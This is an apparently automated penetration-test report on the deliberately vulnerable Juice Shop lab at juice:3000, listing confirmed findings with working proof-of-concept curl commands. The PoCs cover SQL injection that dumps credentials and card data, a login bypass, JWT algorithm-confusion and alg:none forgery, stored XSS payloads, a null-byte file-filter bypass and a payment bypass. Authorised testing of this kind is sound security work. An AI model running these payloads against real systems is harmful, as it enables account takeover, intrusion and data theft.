# Task #7 — Report

- **Objective:** identify security vulnerabilities in the application, strictly within http://juice:3000.
- **Status:** achieved
- **Planner rounds:** 5
- **Coverage:** 38/38 in-scope assets (100.0%)
- **Findings:** 11 · **Facts:** 11 · **Assets:** 40

## Objectives

- [x] identify security vulnerabilities in the application, strictly within http://juice:3000.

## Findings

### #221 — Stored DOM XSS: unsanitized attacker-supplied lastLoginIp reaches Angular bypassSecurityTrustHtml(<small>${lastLoginIp}</small>) innerHTML sink

- **Severity:** high
- **State:** confirmed
- **From intent:** Chain the JWT key-confusion forgery with the client-side lastLoginIp sink on http://juice:3000: mint an HS256 token using http://juice:3000/encryptionkeys/jwt.pub whose data.lastLoginIp contains an HTML/JS payload, have it persisted via GET /rest/saveLoginIp (or confirm login already stores it), then verify the Angular UI renders lastLoginIp via bypassSecurityTrustHtml(`<small>${lastLoginIp}</small>`) so an attacker-controlled token yields DOM XSS.

SINK (confirmed in shipped client bundle http://juice:3000/main.js): the app-last-login-ip component (route #/privacy-security/last-login-ip) does
  parseAuthToken(){ let t={}, i=localStorage.getItem(`token`); i&&(t=d$1(i), t.data.lastLoginIp && (this.lastLoginIp=this.sanitizer.bypassSecurityTrustHtml(`<small>${t.data.lastLoginIp}</small>`))) }
with template consts [[3,`innerHTML`]] and binding ny(`innerHTML`, n.lastLoginIp, Zw) — i.e. the JWT claim data.lastLoginIp is injected as HTML with trust explicitly bypassed, and no CSP is served (GET / returns no Content-Security-Policy header).

INJECTION (confirmed, persisted): the value that ends up in the claim is the users.lastLoginIp DB column, which is NOT sanitized when written by two paths, and the login handler copies it verbatim into the signed token:
 a) Unauthenticated mass assignment on registration: POST /api/Users {"email":"i212mass@test.local","password":"Passw0rd!212","passwordRepeat":"Passw0rd!212","lastLoginIp":"<img src=x onerror=alert(1)>", "securityQuestion":{"id":1},"securityAnswer":"x"} -> 201 and the created row is returned with "lastLoginIp":"<img src=x onerror=alert(1)>" (user id 30, stored raw).
 b) Authenticated (trivially forged) mass assignment on PUT /api/Users/:id, which performs NO sanitization and NO ownership check: with an unsigned alg:"none" token for id 30, PUT /api/Users/1 (the admin account) {"lastLoginIp":"<img src=x onerror=alert(1)>"} -> 200 and the response row shows the raw payload stored; same for PUT /api/Users/29. Unauthenticated PUT /api/Users/29 -> 401, so the alg:none forgery (or jwt.pub HS256 key confusion) is the bypass.
 c) After any such write, POST /rest/user/login for that account returns a token whose payload contains the raw payload: "lastLoginIp":"<img src=x onerror=alert('viaPUT')>". The Angular component then feeds exactly this string into bypassSecurityTrustHtml + [innerHTML], so opening the privacy-security/last-login-ip page with that token in localStorage executes the handler.

CONTRAST — the "intended" header path is NOT exploitable: GET /rest/saveLoginIp (JWT required, 401 without) does take the client IP from the True-Client-IP header and persists it, but runs it through server-side sanitize-html 1.4.2 (version read from the leaked /ftp/package.json.bak): `<img src=x onerror=alert(1)>`, `<svg/onload=alert(1)>`, `<script>`, `<iframe>`, `<style>`, `<form>`, `<video><source onerror=...>`, `<details open ontoggle=...>` all collapse to '' ; `<a href="javascript:...">`/data:/ is stripped to `<a>`; style/class/id/on* attributes are dropped. Only a small allow-list survives (div, ul/li/ol, em, i, strong, code, pre, blockquote, table/caption/tbody/thead/tr/th/td, p, a[href http(s)/protocol-relative/mailto/ftp], br, hr, h3, h4, h6, strike, nl). POST /rest/user/login also ignores True-Client-IP/X-Forwarded-For for lastLoginIp (previous value kept). So the exploit must use the DB-write paths (a)/(b), not the header.

CAVEAT: no browser/JS engine exists in this environment (no chromium/firefox/node/deno/bun; no js2py/dukpy/selenium/playwright), so script execution was not runtime-captured; the finding rests on the verified bundle sink plus the verified server persistence of the unescaped payload into the token claim. This also matches the unsolved challenge "HTTP-Header XSS / httpHeaderXssChallenge" (still solved=false) whose intended route appears to be the sanitized header path.

STATE CHANGED: users.lastLoginIp for id 1 (admin@juice-sh.op) and id 29 (i212victim@test.local) and id 30 (i212mass@test.local) currently hold XSS payload strings ("<img src=x onerror=alert(1)>" / "...alert('viaPUT')>") — restore before other tests if login pages behave oddly.

PoC files: work dir i212 — tok29_hs.txt (HS256 forged with jwt.pub), tok29_none.txt / tok30_none.txt (alg:none), putF.json (admin write), reg2.json, vlogin3.json, forge.py, probe_sanitizer.py, probe2.py.

**PoC:**

```
1) grep of client bundle: sanitizer.bypassSecurityTrustHtml(`<small>${t.data.lastLoginIp}</small>`) + ny(`innerHTML`, n.lastLoginIp, Zw) on route privacy-security/last-login-ip.
2) curl -X POST http://juice:3000/api/Users -H 'Content-Type: application/json' -d '{"email":"i212mass@test.local","password":"Passw0rd!212","passwordRepeat":"Passw0rd!212","lastLoginIp":"<img src=x onerror=alert(1)>","securityQuestion":{"id":1},"securityAnswer":"x"}'  -> 201 {"data":{"id":30,...,"lastLoginIp":"<img src=x onerror=alert(1)>"}}
3) NONE_TOKEN=<alg:none payload {"data":{"id":30,...},"bid":12}>; curl -X PUT http://juice:3000/api/Users/1 -H "Authorization: Bearer $NONE_TOKEN" -H 'Content-Type: application/json' -d '{"lastLoginIp":"<img src=x onerror=alert(1)>"}' -> 200 {"data":{"id":1,"email":"admin@juice-sh.op",...,"lastLoginIp":"<img src=x onerror=alert(1)>"}}
4) curl -X POST http://juice:3000/rest/user/login -d '{"email":"i212victim@test.local","password":"Passw0rd!212"}' -> token payload "lastLoginIp":"<img src=x onerror=alert('viaPUT')>" (raw, unsanitized) => rendered by the component above as innerHTML.
Victim action: log in as the poisoned account and open http://juice:3000/#/privacy-security/last-login-ip => handler fires.
```

### #219 — Free Deluxe membership upgrade by sending an empty JSON body to POST /rest/deluxe-membership (payment bypass)

- **Severity:** high
- **State:** confirmed
- **From intent:** Assess business-logic flaws on http://juice:3000 by using the exposed premium key at http://juice:3000/encryptionkeys/premium.key to forge a deluxe membership and by manipulating coupon/basket/checkout flows (coupon reuse, negative quantity, price tampering) to obtain goods or privileges for free.

The deluxe membership upgrade endpoint POST http://juice:3000/rest/deluxe-membership accepts an empty JSON object and grants the deluxe role without any payment, paymentMode validation or premium-key check.

Logged in as the plain customer demo (user id 17, role customer) via POST /rest/user/login {"email":"demo","password":"demo"}. Then:
- POST /rest/deluxe-membership with body {} -> HTTP 200 {"status":"success","data":{"confirmation":"Congratulations! You are now a deluxe member!","token":"<new JWT with role":"deluxe">"}}
- GET /api/Users/17 -> role "deluxe", deluxeToken "5348155ad27ad140ed058b4ec08815e3250870ec28e87207a997a885a58b41db" (was "" before), updatedAt bumped.
- The JWT returned embeds role=deluxe, deluxeToken=<new token>.
- GET /api/Challenges?key=freeDeluxeChallenge -> "solved":true ("Deluxe Fraud — Obtain a Deluxe Membership without paying for it"), confirming the intended challenge was triggered.

Variations that did NOT work (so the bypass is specifically the absent body): {"paymentMode":"card"} -> 400 "WHERE parameter \"id\" has invalid \"undefined\" value"; {"paymentMode":"card","data":{}} and {"data":{"paymentMode":"card"}} -> 400 "Something went wrong. Please try again!". The frontend (main.js) calls upgradeToDeluxe(paymentMode, paymentId) with paymentMode card/paypal/wallet and paymentId from the payment step — omitting both means the server-side payment validation is skipped entirely and the membership row is updated for the token's own user.
Also relevant: the premium key intended to gate/pay for this is publicly downloadable at http://juice:3000/encryptionkeys/premium.key (200, 50 bytes: "1337133713371337.EA99A61D92D2955B1E9285B55BF2AD42"), and the premiumPaywallChallenge ciphertext is embedded unauthenticated in GET /api/Challenges?key=premiumPaywallChallenge (112-byte AES block, not decryptable with the premium.key material tried: AES-128-CBC key=unhex(EA99A6...AD42), iv="1337133713371337" -> bad padding), so that paywall remains unsolved.
Impact: any registered customer is upgraded to the paid deluxe tier (deluxe pricing) for free; repeatable per account.

**PoC:**

```
POST /rest/user/login {"email":"demo","password":"demo"} -> 200 (role customer, bid 10)

POST /rest/deluxe-membership
Authorization: Bearer <demo JWT>
Content-Type: application/json

{}
-> HTTP/1.1 200
{"status":"success","data":{"confirmation":"Congratulations! You are now a deluxe member!","token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJzdGF0dXMiOiJzdWNjZXNzIiwiZGF0YSI6eyJpZCI6MTcs...InJvbGUiOiJkZWx1eGUiLCJkZWx1eGVUb2tlbiI6IjUzNDgxNTVhZDI3YWQxNDBlZDA1OGI0ZWMwODgxNWUzMjUwODcwZWMyOGU4NzIwN2E5OTdhODg1YTU4YjQxZGIi...}}

GET /api/Users/17 (Bearer demo JWT) -> 200
{"data":{"id":17,"email":"demo","role":"deluxe","deluxeToken":"5348155ad27ad140ed058b4ec08815e3250870ec28e87207a997a885a58b41db",...}}

GET /api/Challenges?key=freeDeluxeChallenge -> {"key":"freeDeluxeChallenge","solved":true}
```

### #218 — Purchase of a hidden/deleted product — Christmas Super-Surprise-Box (2014) can be added to basket via API and checked out (business-logic bypass of catalogue restriction)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Assess business-logic flaws on http://juice:3000 by using the exposed premium key at http://juice:3000/encryptionkeys/premium.key to forge a deluxe membership and by manipulating coupon/basket/checkout flows (coupon reuse, negative quantity, price tampering) to obtain goods or privileges for free.

Product id 10 "Christmas Super-Surprise-Box (2014 Edition)" is soft-deleted in the database (Products.deletedAt = 2026-10-25 03:30:16.168) and therefore hidden from the shop UI, but the API does not enforce the restriction: the item can be added to a basket and checked out, returning an order confirmation. This matches the app's own challenge christmasSpecialChallenge ("Order the Christmas special offer of 2014"), which flipped to solved=true as a result.

Steps (logged in as demo / user id 17, basket id 10):
1. POST /api/BasketItems {"ProductId":10,"BasketId":10,"quantity":1} -> 200 {"data":{"id":11,"ProductId":10,"BasketId":10,"quantity":1}}
2. GET /rest/basket/10 -> the product is returned with "deletedAt":"2026-10-25T03:30:16.168Z" (confirming it is a deleted/hidden product).
3. POST /rest/basket/10/checkout {"couponData":null,"orderDetails":{"paymentId":2,"addressId":2,"deliveryMethodId":3}} -> 200 {"orderConfirmation":"fe01-ae704f2bbb6434cc"} (an order was created for the hidden product at the catalogue price 29.99).
4. GET /api/Challenges?key=christmasSpecialChallenge -> "solved":true ("Order the Christmas special offer of 2014").

Root cause class: product visibility is enforced only by the frontend / default query filter (Products where deletedAt is null); the BasketItems creation and checkout paths look products up by id without checking deletedAt, so discontinued or otherwise hidden inventory can still be bought. Cheap but real impact (unavailable/withdrawn goods purchasable, plus integrity of catalogue rules).

**PoC:**

```
POST /api/BasketItems   {"ProductId":10,"BasketId":10,"quantity":1}  (Bearer demo JWT)
-> 200 {"status":"success","data":{"id":11,"ProductId":10,"BasketId":10,"quantity":1}}

GET /rest/basket/10
-> {"data":{"id":10,"UserId":17,"Products":[{"id":10,"name":"Christmas Super-Surprise-Box (2014 Edition)","price":29.99,"deletedAt":"2026-10-25T03:30:16.168Z","BasketItem":{"id":11,"quantity":1}}]}}

POST /rest/basket/10/checkout {"couponData":null,"orderDetails":{"paymentId":2,"addressId":2,"deliveryMethodId":3}}
-> 200 {"orderConfirmation":"fe01-ae704f2bbb6434cc"}

GET /api/Challenges?key=christmasSpecialChallenge -> {"key":"christmasSpecialChallenge","solved":true}
```

### #215 — Unauthenticated SQL injection in /rest/products/search?q= allows full SQLite schema and password-hash dump (UNION/boolean/error-based)

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test for SQL/NoSQL injection in the unauthenticated product search API at http://juice:3000/rest/products/search?q= (and the related /rest/products/reviews search and /api/Products query params) using UNION/boolean/error-based payloads to confirm a second, data-extraction injection point that can dump the SQLite schema and unsalted MD5 password hashes for all users, complementing the login SQLi.

GET http://juice:3000/rest/products/search?q= is unauthenticated and concatenates q raw into a SQLite query (SELECT * FROM Products WHERE ((name LIKE '%q%' OR description LIKE '%q%') AND deletedAt IS NULL) ORDER BY name).

Evidence of injection, all reproduced live in this run:
1) Error-based: q=apple' -> HTTP 500 "SQLITE_ERROR: near \"'%'\": syntax error".
2) UNION-based: breakout `'))` + `--`; the result set has 10 columns (9/11 give "SELECTs to the left and right of UNION do not have the same number of result columns", 10 succeeds).
   - Schema dump: `zzz')) UNION SELECT 1,group_concat(name),3,4,5,6,7,8,9,10 FROM sqlite_master WHERE type='table'--` -> Users,Addresses,Baskets,Products,BasketItems,Captchas,Cards,Challenges,ChallengeDependencies,Complaints,Deliveries,Feedbacks,Hints,ImageCaptchas,Memories,PrivacyRequests,Quantities,Recycles,SecurityQuestions,SecurityAnswers,Wallets; group_concat(sql) yields the full CREATE TABLE statements (columns of Users including password/deluxeToken/totpSecret/lastLoginIp).
   - Credential dump: `... group_concat(id||':'||email||':'||password||':'||role,' | ') FROM Users` returns all 28 users with 32-hex unsalted MD5 hashes, e.g. 1:admin@juice-sh.op:0192023a7bbd73250516f069df18b500:admin (md5("admin123")), 2:jim@juice-sh.op:e541ca7ecf72b8d1286474fc613e5e45, 4:bjoern.kimminich@gmail.com:6edd9d726cbdc873c539e41ae8757b8c:admin, 17:demo:fe01ce2a7fbac8fafaed7c982a04e229 (md5("demo")). Unsalted MD5 => offline cracking of every account, including admins and deluxe users.
   - Additional tables from the same injection: Cards -> 1/4/4815205605542754/Bjoern Kimminich, 3/1/4716190207394368/Administrator, 5/2/5107891722278705/Jim ... (payment card numbers + cardholder names); SecurityAnswers -> id/UserId/SecurityQuestionId/sha256(answer) rows usable for account recovery attacks.
3) Boolean-based blind: `zzz')) OR 1=1--` -> 34159 bytes (all products) vs `zzz')) OR 1=2--` -> 30 bytes; sub-select predicate extraction confirmed with `OR (SELECT substr(password,1,1) FROM Users WHERE id=1)='0'` (true) vs ='9' (false) and email='admin' vs 'xxxxx'.
4) Time-based heavy query: cross-join of Users 5x with >0 -> ~205 ms vs ~25 ms baseline.

The application itself flags this as the intended injection point: GET /api/Challenges?key=unionSqlInjectionChallenge now returns solved:true (name "User Credentials", "Retrieve a list of all user credentials via SQL Injection"), independent of the POST /rest/user/login SQLi auth bypass.

Not injectable (tested): /rest/products/reviews does not exist (500 "Unexpected path"); /api/Products is parameterized (q=/name=/description= produce no SQL error, and Sequelize operators are rejected: ?name[$like]=%apple% -> 500 "Invalid value { '$like': '%apple%' }").

Artifacts: work210/PoC.md, work210/q.py, work210/dump_users.json, work210/dump_tables.json, work210/dump_schema.json, work210/timing.sh.

**PoC:**

```
curl -s -G 'http://juice:3000/rest/products/search' --data-urlencode "q=zzz')) UNION SELECT 1,group_concat(id||':'||email||':'||password||':'||role,' | '),3,4,5,6,7,8,9,10 FROM Users--"

-> {"status":"success","data":[{"id":1,"name":"1:admin@juice-sh.op:0192023a7bbd73250516f069df18b500:admin | 2:jim@juice-sh.op:e541ca7ecf72b8d1286474fc613e5e45:customer | 3:bender@juice-sh.op:0c36e517e3fa95aabf1bbffc6744a4ef:customer | ... (28 users)","description":"3",...}]}

# error-based
curl -s 'http://juice:3000/rest/products/search?q=apple%27'
-> HTTP 500 <h2><em>500</em> Error: SQLITE_ERROR: near "'%'": syntax error</h2>

# schema
curl -s -G 'http://juice:3000/rest/products/search' --data-urlencode "q=zzz')) UNION SELECT 1,group_concat(sql,' | '),3,4,5,6,7,8,9,10 FROM sqlite_master WHERE type='table'--"
-> CREATE TABLE `Users` (`id` INTEGER PRIMARY KEY AUTOINCREMENT, `email` VARCHAR(255) UNIQUE, `password` VARCHAR(255), `role` VARCHAR(255) ..., `deluxeToken` ..., `totpSecret` ...) | CREATE TABLE `Cards` (...) | ...

# boolean blind
curl -s -o /dev/null -w '%{size_download}\n' -G 'http://juice:3000/rest/products/search' --data-urlencode "q=zzz')) OR 1=1--"   -> 34159
curl -s -o /dev/null -w '%{size_download}\n' -G 'http://juice:3000/rest/products/search' --data-urlencode "q=zzz')) OR 1=2--"   -> 30
```

### #209 — Unauthenticated review creation at PUT /rest/products/:id/reviews with attacker-controlled author (impersonation / stored-XSS primitive)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Assess missing authorization and filesystem exposure on http://juice:3000: confirm unauthenticated product tampering via PUT http://juice:3000/api/Products/:id and unauthenticated review writes, and enumerate the exposed static directory at http://juice:3000/ftp/ (extension-filter bypass) for leaked secrets and source/package files.

Intent 195. PUT /rest/products/:id/reviews creates a review with no authentication or ownership check; the "author" field is fully controlled by the caller, so an anonymous client can post reviews under any identity (e.g. admin@juice-sh.op) on any product. The record is written permanently (verified via the public read endpoint) and the raw message/author are returned unencoded, making this endpoint the delivery vehicle for stored XSS (being confirmed under a separate intent).

PoC:
  PUT /rest/products/1/reviews HTTP/1.1
  Host: juice:3000
  Content-Type: application/json
  {"message":"unauth review write test by pentest (no auth header)","author":"anonymous-tester"}
  -> HTTP 201 {"status":"success"}

  GET /rest/products/1/reviews -> 200
  {"status":"success","data":[... {"product":"1","message":"unauth review write test by pentest (no auth header)","author":"anonymous-tester","_id":"4QS6yjaEF7FZeJiEi"}]}

Impact: review/reputation integrity of the shop, impersonation of other users in UI-rendered content, and a persistent injection primitive.
Artifacts: work195/PoC.md

**PoC:**

```
curl -s -X PUT http://juice:3000/rest/products/1/reviews -H 'Content-Type: application/json' -d '{"message":"unauth review write test by pentest (no auth header)","author":"anonymous-tester"}' -> 201 {"status":"success"}; curl -s http://juice:3000/rest/products/1/reviews | grep anonymous-tester
```

### #208 — Static /ftp directory disclosed and "only .md/.pdf" filter bypassed via %2500 null byte, exposing backups, confidential docs and a KeePass database

- **Severity:** high
- **State:** confirmed
- **From intent:** Assess missing authorization and filesystem exposure on http://juice:3000: confirm unauthenticated product tampering via PUT http://juice:3000/api/Products/:id and unauthenticated review writes, and enumerate the exposed static directory at http://juice:3000/ftp/ (extension-filter bypass) for leaked secrets and source/package files.

Intent 195. http://juice:3000/ftp/ serves a serve-index listing to anonymous users and the per-file verifier (build/routes/fileServer.js:68) only checks that the requested name ends with .md or .pdf. Appending a double-encoded null byte plus an allowed extension (%2500.md -> %00.md) makes the check pass while the filesystem truncates the path at the NUL, so every non-.md/.pdf file in the directory is downloadable without authentication.

Files retrieved (all HTTP 200, no auth):
* package.json.bak (4263 B) - full manifest, dependency/version inventory (express ~4.16, jsonwebtoken ~8, sequelize ~4, sanitize-html 1.4.2, ...), confirms app version 6.2.0-SNAPSHOT (older release).
* package-lock.json.bak (750353 B) - complete resolved dependency tree, ideal for CVE triage.
* incident-support.kdbx (3246 B) - valid KeePass 2 database (magic 03 D9 A2 9A 67 FB 4B B5); offline master-password cracking yields the company's credential store.
* coupons_2013.md.bak (131 B) - obfuscated coupon-code list.
* encrypt.pyc (573 B) - Python bytecode referencing announcement.md / announcement_encrypted.md and "confidential_document", i.e. the encryption routine for the published ciphertext.
* acquisitions.md - explicitly marked "This document is confidential! Do not distribute!" (planned stock-market-sensitive acquisitions).
* suspicious_errors.yml - SIEM detection rules for the app; useful for an attacker to know what is logged.
* eastere.gg (riddle with base64 path), legal.md, quarantine/ (4 juicy_malware_*.url shortcuts).
* order_245f-a5c60803ed8d2308.pdf / order_e8cf-f9eadab255d774aa.pdf - order confirmation PDFs containing customer e-mail addresses, downloadable with no authentication/session.

Directory listing itself (GET /ftp/) also discloses the filenames of every restricted file, so no guessing is needed. Path traversal outside /ftp/ is blocked (..%2f..%2f -> 403 ForbiddenError, serve-index/index.js:129).

PoC:
  GET /ftp/                              -> 200 listing directory /ftp/
  GET /ftp/package.json.bak              -> 403 "Only .md and .pdf files are allowed!" (fileServer.js:68)
  GET /ftp/package.json.bak%2500.md      -> 200, 4263 bytes of package.json
  GET /ftp/incident-support.kdbx%2500.md -> 200, 3246-byte KeePass DB
Artifacts: work195/PoC.md, work195/raw_*, work195/ftp_index.html, work195/quarantine.html

**PoC:**

```
for f in package.json.bak package-lock.json.bak incident-support.kdbx coupons_2013.md.bak encrypt.pyc; do curl -s -o "dl_$f" -w "$f %{http_code} %{size_download}\n" "http://juice:3000/ftp/${f}%2500.md"; done  ->  200 4263 / 200 750353 / 200 3246 / 200 131 / 200 573 (direct GET without %2500.md returns 403)
```

### #207 — Unauthenticated product tampering via PUT /api/Products/:id (missing authorization, mass assignment)

- **Severity:** high
- **State:** confirmed
- **From intent:** Assess missing authorization and filesystem exposure on http://juice:3000: confirm unauthenticated product tampering via PUT http://juice:3000/api/Products/:id and unauthenticated review writes, and enumerate the exposed static directory at http://juice:3000/ftp/ (extension-filter bypass) for leaked secrets and source/package files.

Intent 195. The JSON API's update handler on /api/Products/:id is reachable without any Authorization header, while the sibling POST (create) and DELETE handlers on the same collection correctly return 401 UnauthorizedError. The handler also accepts arbitrary object fields (mass assignment), so an anonymous attacker can rewrite name, description, price, deluxePrice and image of any product in the catalogue, permanently changing prices shown to all users and enabling business/financial manipulation (e.g. price 1.99 -> 0.01 or a product renamed/defaced). The change is persisted server-side; the original values were restored after testing.

PoC (no token, no cookie):
  PUT /api/Products/1 HTTP/1.1
  Host: juice:3000
  Content-Type: application/json
  {"name":"Apple Juice (1000ml) HACKED","price":0.01,"description":"tampered"}
  -> HTTP 200 {"status":"success","data":{"id":1,"name":"Apple Juice (1000ml) HACKED","description":"tampered","price":0.01,"deluxePrice":0.99,...,"updatedAt":"2026-10-25T03:33:03.702Z"}}

Persistence check: GET /api/Products/1 (no token) -> 200 with the tampered values.
Contrast (guard present): POST /api/Products -> 401; DELETE /api/Products/2 -> 401.
Artifacts: work195/PoC.md

**PoC:**

```
curl -s -X PUT http://juice:3000/api/Products/1 -H 'Content-Type: application/json' -d '{"name":"Apple Juice (1000ml) HACKED","price":0.01,"description":"tampered"}' -> 200 {"status":"success","data":{...,"price":0.01,...}}; then curl -s http://juice:3000/api/Products/1 shows the modified row
```

### #204 — CAPTCHA answer disclosed in /rest/captcha, letting unauthenticated automated feedback/complaint submission

- **Severity:** low
- **State:** confirmed
- **From intent:** Assess client-side injection vulnerabilities on http://juice:3000: verify DOM XSS via the q parameter at http://juice:3000/#/search?q= and the orderId sink at http://juice:3000/#/track-result?id=, test stored XSS through unauthenticated review creation at http://juice:3000/rest/products/1/reviews (PUT/POST) whose raw message/author is returned unencoded, and check the Socket.IO challenge handler at http://juice:3000/socket.io/.

GET /rest/captcha returns the captcha id, the human-readable arithmetic expression AND its plaintext answer, so the anti-automation control on POST /api/Feedbacks (and other captcha-protected endpoints) can be solved programmatically by any anonymous client. Demonstrated by fetching a captcha and immediately POSTing a feedback row without any token: HTTP 201 with Location /api/Feedbacks/9. HTML in the comment is stripped server-side (""), so this is abuse/automation, not stored XSS. /api/Feedbacks is also readable without authentication (all rows returned).

**PoC:**

```
curl -s http://juice:3000/rest/captcha
=> {"captchaId":1,"captcha":"1-10-2","answer":"-11"}

curl -i -X POST http://juice:3000/api/Feedbacks -H 'Content-Type: application/json' \
  --data '{"comment":"<img src=x onerror=alert(1)>","rating":5,"captchaId":1,"captcha":"-11"}'
=> HTTP/1.1 201 Created
   Location: /api/Feedbacks/9
   {"status":"success","data":{"id":9,"comment":"","rating":5,...}}

curl -s http://juice:3000/api/Feedbacks   # no token required
=> {"status":"success","data":[ ...9 rows... ]}
```

### #203 — Unauthenticated write to product reviews persists attacker-controlled raw HTML (PUT /rest/products/:id/reviews)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Assess client-side injection vulnerabilities on http://juice:3000: verify DOM XSS via the q parameter at http://juice:3000/#/search?q= and the orderId sink at http://juice:3000/#/track-result?id=, test stored XSS through unauthenticated review creation at http://juice:3000/rest/products/1/reviews (PUT/POST) whose raw message/author is returned unencoded, and check the Socket.IO challenge handler at http://juice:3000/socket.io/.

The review update endpoint accepts requests without any Authorization header and creates a new review row with an attacker-chosen message, which the API then returns completely unencoded. Triggered from an unauthenticated session; review _id 3qsCub9WMzDFgH5eE is still stored on product 1 and returned raw. The Angular review list currently renders message/author through interpolation (text), so script execution in the shipped UI was not achieved, but any other consumer of this API (mobile client, report/export, future view) receives an unescaped HTML payload and the endpoint is still a missing-authorization/data-integrity flaw (the equivalent POST /rest/products/reviews requires a token).

**PoC:**

```
curl -i -X PUT http://juice:3000/rest/products/1/reviews -H 'Content-Type: application/json' --data '{"id":"jhzh6NPdz3BGJe8NA","message":"<iframe src=\"javascript:alert(`xss1`)\">"}'
=> HTTP/1.1 201 Created
   {"status":"success"}

curl -s http://juice:3000/rest/products/1/reviews
=> {"status":"success","data":[...{"product":"1","message":"<iframe src=\"javascript:alert(`xss1`)\">","likesCount":0,"likedBy":[],"_id":"3qsCub9WMzDFgH5eE","liked":true}]}

Note: client bundle renders reviews with `Cy(t.message)` (text node), so this is not (yet) a stored-XSS execution in the web UI.
```

### #197 — JWT algorithm confusion (RS256->HS256): tokens forged with the publicly served /encryptionkeys/jwt.pub are accepted

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test authentication and session weaknesses on http://juice:3000 by probing the POST /rest/user/login endpoint for SQL injection auth bypass and attempting RS256->HS256 JWT forgery using the publicly exposed http://juice:3000/encryptionkeys/jwt.pub, then use any admin token to reach protected endpoints such as http://juice:3000/rest/user/authentication-details to confirm account takeover.

The RSA public key used to verify session JWTs is served unauthenticated at http://juice:3000/encryptionkeys/jwt.pub (200, 248 bytes, PEM "BEGIN RSA PUBLIC KEY"). The verifier accepts tokens whose header says HS256 and which are HMAC-SHA256 signed with that public key file as the shared secret (classic algorithm-confusion / key-confusion). Proof: a token carrying a non-existent identity (data.id=999, email phantom@evil.local, role=admin) that no login could ever have issued is accepted by the authentication layer - /api/Users returns 200 with the full user table (401 when no token is sent), /rest/user/authentication-details returns 200, and GET /rest/basket/1 returns the basket belonging to admin user id 1. /rest/wallet/balance returns 404 for the phantom user (authentication succeeded; only the wallet row is missing) whereas an unauthenticated request returns 401. A genuine customer token (user id 2, role=customer) re-signed with role=admin via HS256 is likewise accepted, so any authenticated customer can mint an admin/arbitrary-identity session without any password or private key.

**PoC:**

```
# public key
curl -s http://juice:3000/encryptionkeys/jwt.pub
-----BEGIN RSA PUBLIC KEY-----
MIGJAoGBAM3CosR73CBNcJsLv5E90NsFt6qN1uziQ484gbOoule8leXHFbyIzPQRozgEpSpiwhr6d2/c0CfZHEJ3m5tV0klxfjfM7oqjRMURnH/rmBjcETQ7qzIISZQ/iptJ3p7Gi78X5ZMhLNtDkUFU9WaGdiEb+SnC39wjErmJSfmGb7i1AgMBAAE=
-----END RSA PUBLIC KEY-----

# forge (work192/forge2.py): header {"typ":"JWT","alg":"HS256"},
# payload {"data":{"id":999,"email":"phantom@evil.local","role":"admin"},"bid":999,"iat":1792899078},
# signature = base64url(HMAC_SHA256(key = exact bytes of jwt.pub, signing_input))

curl -s -o /dev/null -w '%{http_code}' http://juice:3000/api/Users -H "Authorization: Bearer <forged>"   # 200
curl -s -o /dev/null -w '%{http_code}' http://juice:3000/api/Users                                      # 401
curl -s http://juice:3000/rest/basket/1 -H "Authorization: Bearer <forged>" | head -c 120
=> {"status":"success","data":{"id":1,"coupon":null,"UserId":1,...
curl -s http://juice:3000/rest/wallet/balance -H "Authorization: Bearer <forged>"   # 404 (auth OK, user 999 absent)
curl -s http://juice:3000/rest/wallet/balance                                      # 401

# privilege escalation variant: decode legit customer token, set data.role="admin", re-sign HS256 with jwt.pub -> /api/Users 200, /rest/basket/2 200
```

### #196 — SQL injection authentication bypass in POST /rest/user/login yields admin JWT (full account takeover)

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test authentication and session weaknesses on http://juice:3000 by probing the POST /rest/user/login endpoint for SQL injection auth bypass and attempting RS256->HS256 JWT forgery using the publicly exposed http://juice:3000/encryptionkeys/jwt.pub, then use any admin token to reach protected endpoints such as http://juice:3000/rest/user/authentication-details to confirm account takeover.

The login endpoint builds its user lookup without parameterization, so an injected email terminator makes the password predicate irrelevant and returns the first matching user row together with a valid signed JWT. Injecting `' OR 1=1--` authenticates as user id 1 (admin@juice-sh.op, role=admin) with no valid password; the same trick with `jim@juice-sh.op'--` authenticates as user id 2. The issued token is accepted by every protected API endpoint, giving complete account takeover of the administrator account and access to the full user table via /rest/user/authentication-details and /api/Users (both 200, 25 users with email, role, deluxeToken, totpSecret, lastLoginTime), which is 401 without a token.

**PoC:**

```
curl -s -i http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"'"'"' OR 1=1--","password":"x"}'
=> HTTP/1.1 200 OK, {"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZX0sImJpZCI6MSwiaWF0IjoxNzkyODk5MDc4fQ.E1FNVNti98EpdNCuVOMxm6NIScikOI0aQwPOios6rszW2ILBwhjem1LaaPJnNM-_bp2H-YQpLGsJllMDrCuJ_mzd4-oly_IxnM6H3Dle4S1qY6d2b8sblxfpSszUgJxJFPd5uc_-hDwhh9VBr8sf1WNxu9PSFX9EyIG6rhAx5RY","bid":1,"umail":"admin@juice-sh.op"}}

# decoded payload: data.id=1, data.email=admin@juice-sh.op, data.role=admin
curl -s http://juice:3000/rest/user/authentication-details -H "Authorization: Bearer <token>" | head -c 200
=> {"status":"success","data":[{"id":1,...,"email":"admin@juice-sh.op",...,"role":"admin",...
curl -s -o /dev/null -w '%{http_code}' http://juice:3000/rest/user/authentication-details   # no token
=> 401

# per-account variant
curl -s http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"jim@juice-sh.op'"'"'--","password":"x"}'
=> 200, token for data.id=2 (jim@juice-sh.op)
```


## Facts

